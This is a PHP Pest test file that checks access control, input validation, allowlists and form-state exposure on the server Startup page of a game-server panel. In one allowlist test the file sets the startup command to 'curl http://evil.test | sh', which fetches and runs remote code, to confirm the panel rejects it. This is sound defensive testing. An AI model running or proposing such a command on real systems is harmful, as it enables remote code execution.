<?php

use App\Enums\SubuserPermission;
use App\Filament\Server\Pages\Console;
use App\Filament\Server\Pages\Startup;
use App\Models\ActivityLog;
use App\Models\EggVariable;
use App\Models\ServerVariable;
use Filament\Facades\Filament;
use Illuminate\Support\Facades\Http;

use function Pest\Livewire\livewire;

beforeEach(fn () => Filament::setCurrentPanel('server'));
afterEach(fn () => Filament::setCurrentPanel(null));

it('forbids updating a startup variable that belongs to another server', function (): void {
    [$user, $server] = generateTestAccount();
    $foreign = createServerModel();
    $foreign->ensureVariablesExist();

    /** @var ServerVariable $foreignVariable */
    $foreignVariable = $foreign->serverVariables()->firstOrFail();
    $foreignVariable->update(['variable_value' => 'secret-value']);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $foreignVariable->id)
        ->assertForbidden();

    expect($foreignVariable->refresh()->variable_value)->toBe('secret-value');
});

it('forbids updating a startup variable the user cannot view', function (): void {
    [$user, $server] = generateTestAccount();
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => false, 'user_editable' => true]);
    $variable->update(['variable_value' => 'hidden']);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertForbidden();

    expect($variable->refresh()->variable_value)->toBe('hidden');
});

it('updates a startup variable on the tenant server', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string']]);

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('changed');
});

it('validates the gsl token as the string that is stored', function (mixed $value, array $rules): void {
    Http::fake();

    [$user, $server] = generateTestAccount([SubuserPermission::StartupUpdate, SubuserPermission::ControlRestart]);
    $server->egg->forceFill(['features' => ['gsl_token']])->saveOrFail();
    $variable = EggVariable::factory()->create(['egg_id' => $server->egg_id, 'env_variable' => 'STEAM_ACC', 'default_value' => '10', 'rules' => $rules, 'user_viewable' => true, 'user_editable' => true]);
    $server->ensureVariablesExist();

    $this->actingAs($user);
    Filament::setTenant($server);

    // The form state belongs to the client, which can set it to any type.
    livewire(Console::class)
        ->callAction('gsl_token', ['gsltoken' => $value])
        ->assertHasFormErrors(['gsltoken' => 'string']);

    expect($server->serverVariables()->where('variable_id', $variable->id)->value('variable_value'))->toBe('10');
})->with([
    'a boolean' => [false, ['required', 'not_in:0']],
    'a list' => [[str_repeat('x', 30)], ['required', 'max:20']],
]);

it('validates a blank gsl token against the egg rules', function (array $rules, string $value, string $expected): void {
    Http::fake();

    [$user, $server] = generateTestAccount([SubuserPermission::StartupUpdate, SubuserPermission::ControlRestart]);
    $server->egg->forceFill(['features' => ['gsl_token']])->saveOrFail();
    $variable = EggVariable::factory()->create(['egg_id' => $server->egg_id, 'env_variable' => 'STEAM_ACC', 'default_value' => str_repeat('a', 32), 'rules' => $rules, 'user_viewable' => true, 'user_editable' => true]);
    $server->ensureVariablesExist();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Console::class)->callAction('gsl_token', ['gsltoken' => $value]);

    expect($server->serverVariables()->where('variable_id', $variable->id)->value('variable_value'))->toBe($expected);
})->with([
    'empty, required' => [['required', 'size:32'], '', str_repeat('a', 32)],
    'line breaks, required' => [['required', 'size:32'], "\n\n", str_repeat('a', 32)],
    'line breaks, string' => [['string', 'size:32'], "\n\n", str_repeat('a', 32)],
    'line breaks, nullable' => [['nullable', 'string', 'size:32'], "\n\n", ''],
]);

it('validates a blank startup variable value against the egg rules', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string', 'in:alpha,beta', 'max:5']]);
    $variable->update(['variable_value' => 'alpha']);

    $this->actingAs($user);
    Filament::setTenant($server);

    // Livewire requests are not trimmed, and the validator skips "in" and "max" for whitespace-only strings.
    livewire(Startup::class)
        ->call('update', str_repeat("\n", 10), $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('alpha');

    $variable->variable->update(['rules' => ['nullable', 'string', 'in:alpha,beta', 'max:5']]);

    livewire(Startup::class)
        ->call('update', str_repeat("\n", 10), $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('');

    // Saving a blank value again changes nothing, so nothing is logged.
    ActivityLog::query()->delete();

    livewire(Startup::class)
        ->call('update', '', $variable->id)
        ->assertSuccessful();

    expect($variable->refresh()->variable_value)->toBe('')
        ->and(ActivityLog::query()->where('event', 'server:startup.edit')->exists())->toBeFalse();
});

it('allows selecting a startup command inside the egg allowlist', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->egg->forceFill(['startup_commands' => ['java -jar test.jar', 'java -jar other.jar']])->saveOrFail();
    $server->forceFill(['startup' => 'java -jar test.jar'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.startup_select', 'java -jar other.jar')
        ->assertSuccessful();

    expect($server->refresh()->startup)->toBe('java -jar other.jar');
});

it('rejects a startup command outside the egg allowlist', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->egg->forceFill(['startup_commands' => ['java -jar test.jar']])->saveOrFail();
    $server->forceFill(['startup' => 'java -jar test.jar'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.startup_select', 'curl http://evil.test | sh')
        ->assertStatus(422);

    expect($server->refresh()->startup)->toBe('java -jar test.jar');
});

it('rejects a docker image outside the egg allowlist', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupDockerImage]);
    $server->egg->forceFill(['docker_images' => ['ghcr.io/pelican-eggs/yolks:java_21']])->saveOrFail();
    $server->forceFill(['image' => 'ghcr.io/pelican-eggs/yolks:java_21'])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->set('data.image', 'evil/malicious:latest')
        ->assertStatus(422);

    expect($server->refresh()->image)->toBe('ghcr.io/pelican-eggs/yolks:java_21');
});

it('only fills the startup form with the server attributes it shows', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead]);
    $server->forceFill([
        'external_id' => 'billing-1234',
        'docker_labels' => ['proxy.auth' => 'user:hash'],
    ])->saveOrFail();

    $this->actingAs($user);
    Filament::setTenant($server);

    $page = livewire(Startup::class)
        ->assertSuccessful()
        ->assertSchemaStateSet([
            'image' => $server->image,
            'startup' => $server->startup,
        ]);

    // The whole form state is sent to the browser, so nothing but the fields of the form may be in it.
    expect($page->get('data'))
        ->not->toHaveKeys(['external_id', 'docker_labels', 'owner_id', 'node_id', 'allocation_id', 'egg_id'])
        ->and(json_encode($page->get('data')))
        ->not->toContain('billing-1234')
        ->not->toContain('user:hash');
});

it('shows the stored value again when a new startup variable value is refused', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['required', 'string']]);
    $variable->update(['variable_value' => 'alpha']);

    $this->actingAs($user);
    Filament::setTenant($server);

    $path = "data.server_variables.record-$variable->id.variable_value";

    livewire(Startup::class)
        ->assertSet($path, 'alpha')
        ->set($path, '')
        ->assertNotified(trans('server/startup.validation_fail', ['variable' => $variable->variable->name]))
        ->assertSet($path, 'alpha');

    expect($variable->refresh()->variable_value)->toBe('alpha');
});

it('does not keep a startup variable change when its activity cannot be logged', function (): void {
    [$user, $server] = generateTestAccount([SubuserPermission::StartupRead, SubuserPermission::StartupUpdate]);
    $server->ensureVariablesExist();

    /** @var ServerVariable $variable */
    $variable = $server->serverVariables()->firstOrFail();
    $variable->variable->update(['user_viewable' => true, 'user_editable' => true, 'rules' => ['string']]);
    $original = $variable->variable_value;

    ActivityLog::creating(fn () => throw new RuntimeException('activity log unavailable'));

    $this->actingAs($user);
    Filament::setTenant($server);

    livewire(Startup::class)
        ->call('update', 'changed', $variable->id)
        ->assertNotified(trans('server/startup.fail', ['variable' => $variable->variable->name]));

    expect($variable->refresh()->variable_value)->toBe($original);
});
